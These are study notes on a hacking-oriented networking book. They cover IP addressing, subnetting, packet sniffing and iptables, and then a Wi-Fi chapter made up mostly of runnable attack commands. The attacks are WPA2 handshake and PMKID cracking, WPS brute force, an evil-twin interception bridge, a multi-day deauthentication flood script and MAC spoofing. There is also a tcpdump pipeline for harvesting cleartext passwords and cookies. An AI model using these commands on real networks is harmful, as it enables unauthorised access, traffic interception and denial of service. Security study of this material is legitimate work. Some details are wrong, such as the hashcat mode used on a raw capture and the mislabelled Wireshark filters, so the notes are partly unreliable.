# 📡 Network Basics for Hackers — Complete Notes

> **Book:** Network Basics for Hackers · OccupyTheWeb (OTW) · InfoSec Press 2023  
> **Platform:** Kali Linux

---

## Table of Contents

| # | Chapter |
|---|---------|
| 1 | [Network Basics](#chapter-1--network-basics) |
| 2 | [Subnetting & CIDR](#chapter-2--subnetting--cidr-notation) |
| 3 | [Network Analysis](#chapter-3--network-analysis) |
| 4 | [Linux Firewalls](#chapter-4--linux-firewalls-iptables) |
| 5 | [Wi-Fi Networks](#chapter-5--wi-fi-networks-80211) |
| 6 | [Bluetooth Networks](#chapter-6--bluetooth-networks) |
| 7 | [ARP](#chapter-7--address-resolution-protocol-arp) |
| 8 | [DNS](#chapter-8--domain-name-service-dns) |
| 9 | [SMB](#chapter-9--server-message-block-smb) |
| 10 | [SMTP](#chapter-10--smtp) |
| 11 | [SNMP](#chapter-11--snmp) |
| 12 | [HTTP](#chapter-12--http) |
| 13 | [Automobile Networks](#chapter-13--automobile-networks-can-bus) |
| 14 | [SCADA/ICS](#chapter-14--scadaics-networks) |
| 15 | [RF Networks & SDR](#chapter-15--radio-frequency-networks--sdr) |
| A | [Appendix — Cyber Warrior Wisdom](#appendix-a--cyber-warrior-wisdom-of-master-otw) |

---

# Chapter 1 — Network Basics


---

## Table of Contents
1. [IP Addresses](#1-ip-addresses)
2. [Classes of IP Addresses](#2-classes-of-ip-addresses)
3. [Public vs Private IP](#3-public-vs-private-ip-addresses)
4. [DHCP](#4-dhcp)
5. [NAT](#5-nat)
6. [Ports](#6-ports)
7. [TCP/IP & Protocols](#7-tcpip--protocols)
8. [IP Header](#8-ip-header-anatomy)
9. [TCP Header & Flags](#9-tcp-header--flags)
10. [TCP Three-Way Handshake](#10-tcp-three-way-handshake)
11. [UDP](#11-udp)
12. [Network Topologies](#12-network-topologies)
13. [OSI Model](#13-the-osi-model)
14. [Exercises](#-exercises)

---

## 1. IP Addresses

Every digital device is assigned an **IP address** — like a house address for the internet.

- Current standard: **IPv4** (Internet Protocol version 4)
- Made up of **32 bits** split into **4 octets** (8 bits each)
- Each octet = decimal value **0 to 255** (2⁸ = 256)

```
Binary:   11000000 . 10101000 . 00000001 . 01100101
Decimal:     192   .    168   .     1    .    101
             └── Example IP: 192.168.1.101
```

---

## 2. Classes of IP Addresses

| Class | Range | Purpose |
|-------|-------|---------|
| **A** | `0.0.0.0` – `127.255.255.255` | Very large networks |
| **B** | `128.0.0.0` – `191.255.255.255` | Medium networks |
| **C** | `192.0.0.0` – `223.255.255.255` | Small LANs (most common) |

> Subnet masks vary per class — covered in [Chapter 2](02-subnetting-cidr.md).

---

## 3. Public vs Private IP Addresses

**Problem:** IPv4 has only ~4.3 billion addresses for 7.5 billion people + devices.  
**Solution:** Reuse **private** IP addresses inside LANs — they don't route on the internet.

### Private IP Ranges

| Range | Notes |
|-------|-------|
| `192.168.0.0` – `192.168.255.255` | Most home routers |
| `10.0.0.0` – `10.255.255.255` | Enterprise LANs |
| `172.16.0.0` – `172.16.255.255` | Mid-scale networks |

> 🔍 **Hacker Note:** `ifconfig` on Kali will show your **private** IP. You need NAT (below) to reach the internet.

---

## 4. DHCP

**Dynamic Host Configuration Protocol** — automatically assigns IP addresses to devices on a LAN.

```
Device connects → sends request → DHCP server assigns IP for a "lease" period
```

- IP assignment is **temporary** (dynamic lease)
- On reconnect, you may get a different IP in the same range (e.g. `192.168.0.x`)

---

## 5. NAT

**Network Address Translation** — lets multiple private-IP devices share one public IP.

```
[PC: 192.168.1.10] ─┐
[PC: 192.168.1.11] ─┤──► [NAT Router: 203.x.x.x] ──► Internet
[PC: 192.168.1.12] ─┘
```

**How it works:**
1. Device sends packet → NAT swaps private IP → public IP, records in table
2. Packet travels internet with public IP
3. Response arrives → NAT looks up table → forwards to correct private device

> The devices never know translation is happening.

---

## 6. Ports

Ports are **sub-addresses**. IP = building address. Port = apartment number.

- **65,536 total ports** (2¹⁶)
- First **1,024** = well-known "common ports"

### Must-Know Ports

| Port | Protocol | Service |
|------|----------|---------|
| 21 | TCP | FTP |
| 22 | TCP | SSH |
| 23 | TCP | Telnet |
| 25 | TCP | SMTP (Email) |
| 53 | UDP/TCP | DNS |
| 80 | TCP | HTTP |
| 110 | TCP | POP3 |
| 143 | TCP | IMAP |
| 443 | TCP | HTTPS |
| 445 | TCP | SMB |
| 3389 | TCP | RDP |

### Scan Ports with nmap

```bash
# TCP connect scan
sudo nmap -sT <target-IP>

# UDP scan
sudo nmap -sU <target-IP>
```

---

## 7. TCP/IP & Protocols

**Protocols** = agreed-upon rules for communication, defined in **RFCs (Request for Comments)**.

| Protocol | Full Name | Purpose |
|----------|-----------|---------|
| **IP** | Internet Protocol | Addressing & routing |
| **TCP** | Transmission Control Protocol | Reliable, ordered delivery |
| **UDP** | User Datagram Protocol | Fast, connectionless |
| **HTTP** | HyperText Transfer Protocol | Web browsing |
| **SMTP** | Simple Mail Transfer Protocol | Email |
| **DNS** | Domain Name System | Name → IP resolution |
| **FTP** | File Transfer Protocol | File transfer |
| **SNMP** | Simple Network Mgmt Protocol | Network device management |

---

## 8. IP Header Anatomy

```
 0               1               2               3
 0 1 2 3 4 5 6 7 8 9 0 1 2 3 4 5 6 7 8 9 0 1 2 3 4 5 6 7 8 9 0 1
+-+-+-+-+-+-+-+-+-+-+-+-+-+-+-+-+-+-+-+-+-+-+-+-+-+-+-+-+-+-+-+-+
|Version|  IHL  |Type of Service|          Total Length         |
+-+-+-+-+-+-+-+-+-+-+-+-+-+-+-+-+-+-+-+-+-+-+-+-+-+-+-+-+-+-+-+-+
|         Identification        |Flags|      Fragment Offset    |
+-+-+-+-+-+-+-+-+-+-+-+-+-+-+-+-+-+-+-+-+-+-+-+-+-+-+-+-+-+-+-+-+
|  Time to Live |    Protocol   |         Header Checksum       |
+-+-+-+-+-+-+-+-+-+-+-+-+-+-+-+-+-+-+-+-+-+-+-+-+-+-+-+-+-+-+-+-+
|                       Source Address                          |
+-+-+-+-+-+-+-+-+-+-+-+-+-+-+-+-+-+-+-+-+-+-+-+-+-+-+-+-+-+-+-+-+
|                    Destination Address                        |
+-+-+-+-+-+-+-+-+-+-+-+-+-+-+-+-+-+-+-+-+-+-+-+-+-+-+-+-+-+-+-+-+
```

### Key Fields for Hackers

| Field | Purpose | Hacker Use |
|-------|---------|------------|
| **TTL** | Hops before expiry | OS fingerprinting (Linux≈64, Windows≈128, Cisco≈255) |
| **Protocol** | Inner protocol (TCP=6, UDP=17, ICMP=1) | Identify traffic type |
| **IP Flags** | Fragmentation (DF/MF bits) | Evade IDS/firewalls via fragmentation |
| **Identification** | Unique packet ID | Reassemble fragmented packets |
| **Source/Dest IP** | Sender & receiver | Trace origin; spoofing |
| **Header Checksum** | Integrity | Detect tampering |

> ⚠️ **Attack:** Manipulate IP Flags with `nmap` or `hping3` to fragment packets and evade detection.

---

## 9. TCP Header & Flags

### The 6 TCP Flags

| Flag | Name | Purpose | Hacker Use |
|------|------|---------|------------|
| **SYN** | Synchronize | Open new connection | SYN flood (DoS), stealth scan (`nmap -sS`) |
| **ACK** | Acknowledge | Confirm packet receipt | ACK scan to map firewall rules |
| **FIN** | Finish | Graceful close | FIN scan — closed ports reply RST |
| **RST** | Reset | Hard abort | TCP reset attacks to kill sessions |
| **URG** | Urgent | Immediate processing | Rarely used offensively |
| **PSH** | Push | Skip buffer → app | Interactive sessions (SSH, Telnet) |

> 🎯 **Tip:** Illegal flag combos (SYN+FIN, all flags = XMAS scan) can fingerprint OS or evade detection. Use `nmap` or `hping3`.

### Window Size & OS Fingerprinting

The **Window Size** field + TTL + DF flag can identify sender OS with ~80% accuracy.  
Tool: `p0f` — **passive** OS fingerprinting (no packets sent to target).

---

## 10. TCP Three-Way Handshake

Every TCP connection requires a 3-way handshake before data transfer:

```
CLIENT                                SERVER
  │                                     │
  │─────────── SYN ───────────────────► │  "Hello, I want to talk"
  │                                     │
  │◄────────── SYN-ACK ─────────────── │  "Hi, I'm ready"
  │                                     │
  │─────────── ACK ───────────────────► │  "Great, let's go"
  │                                     │
  │═══════════ DATA TRANSFER ══════════ │
```

> ⚠️ **SYN Flood Attack:** Send massive SYN packets without completing ACK → server's connection table exhausts → **Denial of Service (DoS)**.

---

## 11. UDP

**User Datagram Protocol** — connectionless, "fire and forget."

```
CLIENT                          SERVER
  │                               │
  │──── DATAGRAM ────────────────►│   No ACK. No guarantee.
```

- **Faster** than TCP (no overhead, no handshake)
- **Unreliable** — packets can be lost with no notification
- Best for: streaming, DNS queries, SNMP, NTP

```bash
# UDP port scan (slower — no RST from open ports, nmap waits for timeout)
sudo nmap -sU <target-IP>
```

---

## 12. Network Topologies

### Bus Topology
```
PC1 ──── PC2 ──── PC3 ──── PC4
         (single shared bus)
```
- ✅ Cheap & simple
- ❌ Congestion on busy networks

### Star Topology *(Most common for LANs)*
```
         PC1
          │
PC4 ─── HUB ─── PC2
          │
         PC3
```
- ✅ Independent connections; one failure doesn't affect others
- ❌ Hub/switch = single point of failure

### Ring Topology
```
PC1 → PC2 → PC3 → PC4 → (back to PC1)
```
- ✅ Simple, inexpensive
- ❌ One break = entire network down

### Mesh Topology *(How the internet works)*
```
PC1 ─── PC2
 │  ╲ ╱  │
 │   ╳   │
 │  ╱ ╲  │
PC3 ─── PC4
```
- ✅ Highly resilient, many redundant paths
- ❌ Most expensive, complex
- 📱 Apps like **Briar** use mesh over Wi-Fi/Bluetooth for off-grid comms

---

## 13. The OSI Model

The **Open Systems Interconnection** model — 7 layers describing how network communication works.

**Mnemonic (top → bottom):** **A**ll **P**eople **S**eem **T**o **N**eed **D**ata **P**rocessing  
**Mnemonic (bottom → top):** **P**lease **D**o**N**'t **T**hrow **S**ausage **P**izza **A**way

### OSI Layers + Attack Map

```
┌──────────┬──────────────┬───────────────────────────┬────────────────────────┐
│  Layer 7 │ APPLICATION  │ HTTP, FTP, DNS, SMTP       │ ◄ Exploits             │
├──────────┼──────────────┼───────────────────────────┼────────────────────────┤
│  Layer 6 │ PRESENTATION │ SSL/TLS, Encryption        │ ◄ Phishing             │
├──────────┼──────────────┼───────────────────────────┼────────────────────────┤
│  Layer 5 │ SESSION      │ NetBIOS, RPC, SMB          │ ◄ Session Hijacking    │
├──────────┼──────────────┼───────────────────────────┼────────────────────────┤
│  Layer 4 │ TRANSPORT    │ TCP, UDP                   │ ◄ Reconnaissance       │
├──────────┼──────────────┼───────────────────────────┼────────────────────────┤
│  Layer 3 │ NETWORK      │ IP, ICMP, Routing          │ ◄ MitM Attacks         │
├──────────┼──────────────┼───────────────────────────┼────────────────────────┤
│  Layer 2 │ DATA LINK    │ Ethernet, ARP, MAC         │ ◄ MAC Spoofing         │
├──────────┼──────────────┼───────────────────────────┼────────────────────────┤
│  Layer 1 │ PHYSICAL     │ Cables, Wi-Fi, Signals     │ ◄ Sniffing             │
└──────────┴──────────────┴───────────────────────────┴────────────────────────┘
```

| Layer | Primary Attack |
|-------|----------------|
| Application (7) | **Exploits** — inject code into apps |
| Presentation (6) | **Phishing** — malicious email links |
| Session (5) | **Session Hijacking** — take over a legitimate session |
| Transport (4) | **Reconnaissance** — port scanning |
| Network (3) | **Man-in-the-Middle (MitM)** — intercept traffic |
| Data Link (2) | **MAC Spoofing** — fake hardware address |
| Physical (1) | **Sniffing** — capture raw network traffic |

---

## ⚡ Exercises

1. What is the difference between public and private IP addresses? Is `172.16.242.63` public or private?
2. Run `ifconfig` — what IP does your system use?
3. Run `sudo nmap -sT 127.0.0.1` — what ports are open?
4. Name the 6 TCP flags and what each one does.
5. What are the most common attacks against each OSI layer?

---

## 🔑 Quick Reference

```
IP CLASSES:       A: 0–127.x.x.x  |  B: 128–191.x.x.x  |  C: 192–223.x.x.x
PRIVATE IPs:      10.x.x.x  |  172.16.x.x  |  192.168.x.x
TCP FLAGS:        SYN  ACK  FIN  RST  URG  PSH
TTL BY OS:        Linux ≈ 64  |  Windows ≈ 128  |  Cisco ≈ 255
```

---



---

# Chapter 2 — Subnetting & CIDR Notation


---

## Why Subnetting?

IPv4 gives us 32 bits of address space. Subnetting lets admins **divide a large network into smaller sub-networks** to:
- Use IP space more efficiently
- Reduce broadcast traffic
- Create separate security zones
- Avoid putting thousands of devices on one flat network

---

## Subnets

A **subnet** is a network within a network (Class A, B, or C). Subnets are created by "borrowing" bits from the **host portion** of an IP address to extend the **network ID**.

| Class | Default Network Bits | Default Host Bits |
|-------|---------------------|-------------------|
| A | 8 | 24 |
| B | 16 | 16 |
| C | 24 | 8 |

> Subnetting lets us create network IDs of **any size**, not just the defaults above.

---

## Subnet Masks

A **subnet mask** tells you which bits belong to the **network** and which belong to the **host**.

- Bit = **1** → part of the network
- Bit = **0** → part of the host

```
IP Address:    192 .  168 .    1 .  101
Binary:     11000000.10101000.00000001.01100101

Subnet Mask:   255 .  255 .  255 .    0
Binary:     11111111.11111111.11111111.00000000
                                      └── host portion

Network ID:  192.168.1.0   (AND of IP & mask)
Host range:  192.168.1.1  –  192.168.1.254
Broadcast:   192.168.1.255
```

**Bitwise AND** operation determines the network address:
```
  11000000.10101000.00000001.01100101  (IP)
& 11111111.11111111.11111111.00000000  (mask)
= 11000000.10101000.00000001.00000000  (network = 192.168.1.0)
```

---

## CIDR Notation

**CIDR** = Classless Inter-Domain Routing

Format: `IP/prefix-length` where prefix-length = number of **network bits**

```
192.168.1.0/24   →  24 network bits, 8 host bits  (255.255.255.0)
10.0.0.0/8       →  8 network bits, 24 host bits  (255.0.0.0)
172.16.0.0/16    →  16 network bits, 16 host bits (255.255.0.0)
```

---

## Worked Example — Subnetting a Class C

**Scenario:** You have `192.168.1.0` (Class C, 254 hosts). You need **5 subnets** with max **30 hosts each**.

**Step 1:** Borrow bits from the host portion to create subnets.
- 3 borrowed bits → 2³ = 8 subnets (−2 reserved = **6 usable**)
- 5 remaining host bits → 2⁵ = 32 addresses (−2 reserved = **30 hosts**)  ✅

**Step 2:** Calculate the new subnet mask.
```
Default /24:   11111111.11111111.11111111.00000000
Borrow 3 bits: 11111111.11111111.11111111.11100000
New mask:      255.255.255.224   →   /27
```

**Step 3:** The 6 usable subnets are:

| Subnet | Network | Host Range | Broadcast |
|--------|---------|------------|-----------|
| 1 | 192.168.1.0/27 | .1 – .30 | .31 |
| 2 | 192.168.1.32/27 | .33 – .62 | .63 |
| 3 | 192.168.1.64/27 | .65 – .94 | .95 |
| 4 | 192.168.1.96/27 | .97 – .126 | .127 |
| 5 | 192.168.1.128/27 | .129 – .158 | .159 |
| 6 | 192.168.1.160/27 | .161 – .190 | .191 |

---

## CIDR Quick Reference

| CIDR | Subnet Mask | Hosts per Subnet |
|------|------------|-----------------|
| /24 | 255.255.255.0 | 254 |
| /25 | 255.255.255.128 | 126 |
| /26 | 255.255.255.192 | 62 |
| /27 | 255.255.255.224 | 30 |
| /28 | 255.255.255.240 | 14 |
| /29 | 255.255.255.248 | 6 |
| /30 | 255.255.255.252 | 2 |
| /16 | 255.255.0.0 | 65,534 |
| /8 | 255.0.0.0 | 16,777,214 |

> 💡 **Formula:** Hosts per subnet = 2^(32−prefix) − 2

---

## Hacker Relevance

- Subnet masks tell you **what other IPs are on the same LAN** as a compromised host
- Use `ifconfig` or `ip addr` to see your subnet: `192.168.1.0/24` means scan `.1` to `.254`
- CIDR notation is used everywhere in firewall rules, routing tables, nmap scans:

```bash
# Scan an entire /24 subnet
sudo nmap -sT 192.168.1.0/24

# Block an entire subnet with iptables
sudo iptables -A INPUT -s 10.0.0.0/8 -j DROP
```

---

## ⚡ Exercises

1. What subnet mask gives you 14 usable hosts per subnet?
2. How many subnets can you create from `10.0.0.0/8` using a /24 prefix?
3. What is the broadcast address of `192.168.5.64/26`?
4. Convert `255.255.255.192` to CIDR notation.

---



---

# Chapter 3 — Network Analysis


---

## CLI Network Tools

### ifconfig
```bash
ifconfig                  # View all interfaces
```
Key output fields:
1. IPv4 private IP address
2. Netmask
3. Broadcast IP
4. IPv6 address
5. MAC address
6. Loopback (`127.0.0.1`)

### ping
```bash
ping hackers-arise.com    # Test if host is alive (by domain)
ping 185.230.63.107       # Test by IP
```
Sends ICMP echo requests. If the host responds → it's up.

### netstat
```bash
netstat -a                # All connections
netstat -t                # TCP only
netstat -u                # UDP only
netstat -l                # Listening ports only
netstat -a | grep http    # Filter for HTTP connections
```
Shows every connection coming in or going out. Useful for **finding malware** phoning home.

### ss
```bash
ss                        # Similar to netstat, more info, better format
```

---

## Network Sniffers

A **network sniffer** (packet analyzer / protocol analyzer) intercepts and logs network traffic.

**Uses:**
- Find unencrypted passwords
- Analyze DNS/MitM attack traffic
- Reveal sites visited, cookies, user-agent strings
- Forensic investigation

**Requirement:** NIC must be in **promiscuous mode** — picks up ALL packets, not just ones addressed to it.

**Standard file format:** `.pcap` (packet capture) — used by Wireshark, Snort, aircrack-ng, etc.

**Popular sniffers:**
- `tcpdump` — CLI, lightweight, great for remote/non-GUI systems
- `Wireshark` — GUI, the gold standard
- `tshark` — CLI version of Wireshark
- Network Miner, Capsa, SolarWinds

> **Controversial:** The FBI used a tool called "Carnivore" for 20+ years to sniff suspected criminals' traffic — legal but controversial.

---

## tcpdump

First Linux/UNIX sniffer (1988). Versatile, lightweight, perfect for remote/headless systems.

### Basic Usage
```bash
sudo tcpdump                          # Capture everything
sudo tcpdump -w myoutput.cap          # Save to file
```

### Filter by IP
```bash
sudo tcpdump host 192.168.0.114           # Traffic to/from IP
sudo tcpdump src host 192.168.0.114       # Traffic FROM IP only
sudo tcpdump dst host 192.168.0.114       # Traffic TO IP only
```

### Filter by Port
```bash
sudo tcpdump dst port 80                  # Traffic to port 80
sudo tcpdump -vv dst port 80              # Verbose (decode headers + user-agent)
```

### Filter by TCP Flags
```bash
sudo tcpdump 'tcp[tcpflags]==tcp-syn'     # SYN packets only
sudo tcpdump 'tcp[tcpflags]==tcp-ack'
sudo tcpdump 'tcp[tcpflags]==tcp-fin'
sudo tcpdump 'tcp[tcpflags]==tcp-rst'
sudo tcpdump 'tcp[tcpflags]==tcp-psh'
sudo tcpdump 'tcp[tcpflags]==tcp-urg'
```

### Combine Filters
```bash
sudo tcpdump host 192.168.0.114 and port 80     # AND
sudo tcpdump port 80 or port 443                # OR
sudo tcpdump not host 192.168.0.114             # NOT / Negation
```

### Hunt for Credentials
```bash
# Filter for cleartext passwords on common ports
sudo tcpdump port 80 or port 21 or port 25 or port 110 or port 143 or port 23 -lA \
  | egrep -i -B5 'pass=|pwd=|log=|login=|user=|username=|pw=|passw=|password='
```

### Grab User-Agent & Cookies
```bash
sudo tcpdump -vvAls | grep 'User-Agent'
sudo tcpdump -vvAls | grep 'Set-Cookie|Host|Cookie:'
```

### 3-Way Handshake in tcpdump Output
```
S      = SYN
S.     = SYN-ACK  (tcpdump uses "." for ACK)
.      = ACK
```

---

## Wireshark

GUI-based sniffer — the **de-facto standard**. Built into Kali.

```bash
wireshark &     # Launch from terminal
```

### Three Panes
```
┌─────────────────────────────────────┐
│  #1 Packet List Pane                │  ← Color-coded live packets
├─────────────────────────────────────┤
│  #2 Packet Details Pane             │  ← Header fields of selected packet
├─────────────────────────────────────┤
│  #3 Packet Bytes Pane               │  ← Hex (left) + ASCII (right) payload
└─────────────────────────────────────┘
```

### Wireshark Filters

| Filter | Purpose |
|--------|---------|
| `tcp` | TCP traffic only |
| `udp` | UDP traffic only |
| `http` | HTTP traffic |
| `dns` | DNS traffic |
| `smtp` | SMTP traffic |
| `ip.addr == 192.168.1.107` | Traffic to/from IP |
| `ip.src == 192.168.1.107` | From IP only |
| `ip.dst == 192.168.1.107` | To IP only |
| `tcp.dstport == 80` | TCP to port 80 |
| `tcp contains facebook` | Payload contains string |
| `tcp.flags.rst == 1` | RST flag set |
| `tcp.flags.syn == 1` | SYN flag set |

> **Note:** Use `==` (double equals), not `=`. Single `=` does not work in Wireshark syntax.

### Wireshark Operators

| Operator | Meaning |
|----------|---------|
| `==` | Equal to |
| `!=` | Not equal to |
| `>` | Greater than |
| `<` | Less than |
| `>=` | Greater than or equal |
| `<=` | Less than or equal |
| `contains` | Field contains a value |
| `matches` | Matches a regex |

### Following Streams
Right-click a packet → **Follow** → **TCP Stream**

Shows the full conversation of a session (e.g. follow a rogue employee's connection).

### Statistics
**Statistics** menu → **IPv4 Statistics** → **All Addresses**

Useful for baselining normal traffic and spotting anomalies.

---

## ⚡ Exercises

1. Use `tcpdump` to filter out all traffic not going to/from your IP address.
2. Connect to hackers-arise.com. Use Wireshark to filter only that site's traffic.
3. Use Wireshark to filter for traffic containing the word "hacker."
4. Use `netstat` to find all connections to your system.

---



---

# Chapter 4 — Linux Firewalls (iptables)


---

## What is a Firewall?

A **firewall** blocks certain network traffic going into or out of a computer.
- **Hardware firewall** — protects the whole network
- **Software firewall** — protects only the host it runs on

**iptables** is Linux's built-in, flexible CLI firewall utility. Available since January 2001 as part of the Linux kernel (Netfilter project).

---

## iptables Structure

iptables has three core building blocks: **Tables → Chains → Rules → Targets**

### Tables

| Table | Purpose |
|-------|---------|
| **FILTER** | Default. Packet filtering (allow/block) |
| **NAT** | Rewrite source/destination of packets |
| **MANGLE** | Alter packet headers (e.g. modify TCP header) |
| **RAW** | Exemptions from connection tracking |

### Chains (in FILTER table)

| Chain | Description |
|-------|-------------|
| **INPUT** | Packets **destined for** the local system |
| **OUTPUT** | Packets **leaving** the local system |
| **FORWARD** | Packets being **routed through** the system |

### Targets (Actions)

| Target | Action |
|--------|--------|
| **ACCEPT** | Allow the packet |
| **DROP** | Silently discard (no response to sender) |
| **REJECT** | Discard and send error back to sender |
| **LOG** | Log the packet |
| **RETURN** | Return to calling chain |

---

## Core Commands

```bash
# Install (usually pre-installed)
sudo apt install iptables

# View current rules
sudo iptables -L

# View with line numbers
sudo iptables -L --line-numbers

# View help
sudo iptables -h
```

### Key Options

| Option | Meaning |
|--------|---------|
| `-A` | **Append** rule to chain |
| `-D` | **Delete** rule from chain |
| `-L` | **List** rules |
| `-F` | **Flush** (delete all rules) |
| `-s` | Source address |
| `-d` | Destination address |
| `-p` | Protocol (tcp, udp, icmp) |
| `--dport` | Destination port |
| `-j` | Jump to target (ACCEPT, DROP, REJECT) |

---

## Creating Rules

### Block an IP address
```bash
sudo iptables -A INPUT -s 192.168.1.102 -j DROP
```

### Block an entire subnet
```bash
sudo iptables -A INPUT -s 192.168.1.0/24 -j DROP
```

### Block a specific port
```bash
sudo iptables -A INPUT -p tcp --dport 22 -j DROP     # Block SSH
sudo iptables -A INPUT -p tcp --dport 445 -j DROP    # Block SMB
```

### Allow outbound to a specific site
```bash
sudo iptables -A OUTPUT -p tcp -d amazon.com -j ACCEPT
```

### Block all outbound web traffic (except above)
```bash
sudo iptables -A OUTPUT -p tcp --dport 80 -j DROP
sudo iptables -A OUTPUT -p tcp --dport 443 -j DROP
```

> ⚠️ **Rule Order Matters!** iptables processes rules top-to-bottom. The first match wins.
> Place ACCEPT rules BEFORE DROP rules for the same destination.

### Flush (delete) all rules
```bash
sudo iptables -F
```

---

## Default Policy

```bash
sudo iptables -L    # Shows current default policy (usually ACCEPT)
```

- **Default ACCEPT** = allow everything unless a rule blocks it (permissive)
- **Default DROP** = block everything unless a rule allows it (very secure, very tedious)

---

## Full Example — Restricted Browsing

Allow only `hackers-arise.com` on ports 80/443, block everything else:

```bash
# 1. Allow outbound to hackers-arise.com
sudo iptables -A OUTPUT -p tcp -d hackers-arise.com -j ACCEPT

# 2. Block all other HTTP/HTTPS outbound
sudo iptables -A OUTPUT -p tcp --dport 80 -j DROP
sudo iptables -A OUTPUT -p tcp --dport 443 -j DROP

# 3. Check the table
sudo iptables -L

# 4. Reset when done
sudo iptables -F
```

---

## ⚡ Exercises

1. Create a firewall that only allows connections to `hackers-arise.com` on ports 80 and 443.
2. Add a rule to block port 445 (SMB).
3. Flush all rules when done.

---



---

# Chapter 5 — Wi-Fi Networks (802.11)


---

## Wi-Fi Basics (802.11)

Wi-Fi = **IEEE 802.11** — wireless LAN standard maintained by the IEEE.  
Also called WLAN (Wireless Local Area Network).

### Key Terminology

| Term | Meaning |
|------|---------|
| **AP** | Access Point — where clients connect to get internet |
| **PSK** | Pre-Shared Key — the Wi-Fi password |
| **SSID** | Network name (e.g. "HomeWifi") |
| **ESSID** | Extended SSID — same as SSID but spans multiple APs |
| **BSSID** | Unique identifier of an AP (= AP's MAC address) |
| **Channels** | Wi-Fi operates on channels 1–14 (1–11 in USA) |
| **Power** | Signal strength. US limit = 0.5 watts (FCC) |
| **Range** | Legal limit ≈ 300ft (100m); with high-gain antenna up to 20 miles |
| **Frequency** | 2.4 GHz and 5 GHz |
| **Modes** | master (AP), managed (client), **monitor** (hacker) |

---

## Security Protocols

| Protocol | Year | Notes |
|----------|------|-------|
| **WEP** | ~1997 | Broken — RC4 flaw cracks in minutes |
| **WPA** | 2003 | Short-term fix — TKIP, longer IV (128-bit) |
| **WPA2** | 2004 | AES/CCMP — stronger, but still crackable |
| **WPA3** | ~2018 | Latest — rolling out but not yet widespread |

**WPA2 uses:** AES-based CCMP, pairwise master key (PMK) derived from PSK + SSID.

---

## Required Hardware for Hacking

Standard Wi-Fi cards **cannot inject frames** — required for most attacks.  
**Recommended:** Alfa AWUS036NH (~$40 on Amazon) — compatible with aircrack-ng.

Check compatible chipsets: [aircrack-ng.org compatible cards](https://www.aircrack-ng.org/doku.php?id=compatible_cards)

---

## Core aircrack-ng Commands

```bash
# View wireless interfaces
ifconfig
iwconfig                  # Wireless-only interfaces
iwlist                    # Scan for nearby APs

# Put adapter into monitor mode
sudo airmon-ng start wlan0        # Creates wlan0mon

# Kill processes that cause issues
sudo airmon-ng check kill

# Scan for APs and clients
sudo airodump-ng wlan0mon

# Focus on one AP and one channel, save capture
sudo airodump-ng --bssid <BSSID> -c <channel> --write <filename> wlan0mon
```

---

## Attack 1 — WPA2-PSK (4-Way Handshake)

**Goal:** Capture the WPA2 4-way handshake hash, then crack it offline.

```
Step 1: Monitor mode
sudo airmon-ng start wlan0

Step 2: Scan for targets
sudo airodump-ng wlan0mon

Step 3: Capture handshake on target AP
sudo airodump-ng --bssid <BSSID> -c <channel> --write HackersAriseCrack wlan0mon

Step 4: (Optional) Force a client to reconnect (captures handshake faster)
sudo aireplay-ng --deauth 100 -a <BSSID> wlan0mon

Step 5: Crack the hash with hashcat
hashcat -m 16800 HackersAriseCrack-01.cap /path/to/wordlist.txt
```

> The capture file `HackersAriseCrack-01.cap` contains the hash.  
> Good wordlist: `top10000passwords.txt` from hackers-arise.com

---

## Attack 2 — WPS PIN Bruteforce

**WPS (Wi-Fi Protected Setup)** — press-a-button setup. Introduced a critical flaw:
- PIN = 8 digits, but digit 8 is a checksum
- First 4 and last 3 are checked **separately**
- Total combinations: 10⁴ + 10³ = **11,000** PINs → brute-forceable in hours

Only affects **WPS 1.0** (patched in WPS 2.0, ~2012). Still ~10-20% of APs vulnerable.

```bash
# Find APs with WPS enabled
sudo wash -i wlan0mon

# Brute-force WPS PIN with bully
sudo bully wlan0mon -b <BSSID> -e <ESSID> -c <channel>

# Or with reaver
sudo reaver -i wlan0mon -b <BSSID> -vv
```

---

## Attack 3 — Evil Twin (MitM)

**Goal:** Create a fake AP with the same SSID. Knock clients off real AP → they connect to you → all traffic flows through your machine unencrypted.

```bash
# Step 1: Create fake AP (airbase-ng)
sudo airbase-ng -a aa:bb:cc:dd:ee:ff --essid <TARGET_SSID> -c 6 wlan0mon

# Step 2: Build a bridge (tunnel from fake AP → ethernet → internet)
sudo ip link add name ha type bridge
sudo ip link set ha up
sudo ip link set eth0 master ha
sudo ip link set at0 master ha     # at0 is the AP interface created by airbase-ng

# Step 3: Start DHCP on the tunnel
sudo dhclient ha &

# Step 4: Knock clients off the real AP
sudo aireplay-ng --deauth 1000 <BSSID> wlan0mon --ignore-negative-one

# Step 5: Open Wireshark → select "ha" interface → see all client traffic!
```

---

## Attack 4 — DoS (Deauthentication Flood)

```bash
# One-shot deauth (kicks everyone off)
sudo aireplay-ng --deauth 100 -a <BSSID> wlan0mon

# Persistent DoS script (send deauths every 60s for ~3 days)
#!/bin/bash
for i in $(seq 1 5000); do
    aireplay-ng --deauth 100 -a <BSSID> wlan0mon
    sleep 60
done
```

---

## Attack 5 — PMKID Attack (No Client Needed)

Discovered in 2018 by hashcat developers. Capture the hash from a **single RSN frame** — no client connection required.

```bash
# Install hcxdumptool
git clone https://github.com/ZerBea/hcxdumptool.git && cd hcxdumptool
make && make install

# Install hcxtools
git clone https://github.com/ZerBea/hcxtools.git && cd hcxtools
make && make install

# Put adapter in monitor mode
sudo airmon-ng start wlan0

# Capture PMKID from all nearby APs
sudo hcxdumptool -I wlan0mon -o HackersArisePMKID --enable_status=1

# Target a single AP (create a file with BSSID, no colons or spaces)
echo "<BSSID_NO_COLONS>" > targetBSSID
sudo hcxdumptool -I wlan0mon -o HackersArisePMKID --enable_status=1 \
  --filterlist_ap=targetBSSID --filtermode=2

# Convert to hashcat format
hcxcaptool -z hashoutput.txt HackersArisePMKID

# Crack
hashcat -m 16800 hashoutput.txt top10000passwords.txt
```

---

## Defeating MAC Filtering

MAC filtering allows only specific MAC addresses to connect. Easily bypassed:

```bash
# Step 1: Find authenticated client's MAC with airodump-ng
sudo airodump-ng -c 11 -a --bssid <MAC> wlan0mon

# Step 2: Bring down interface
sudo ifconfig wlan0 down

# Step 3: Spoof to authenticated client's MAC
sudo macchanger -m <target_MAC> wlan0

# Step 4: Bring interface back up
sudo ifconfig wlan0 up
# Now connect normally — MAC whitelist thinks you're a legitimate client
```

---

## Wi-Fi Frame Types (802.11) — Wireshark Filters

| Frame | Type | Wireshark Filter |
|-------|------|-----------------|
| Association Request | Management | `wlan.fc.type==0x00` |
| Association Response | Management | `wlan.fc.type==0x01` |
| Probe Request | Management | `wlan.fc.type==0x04` |
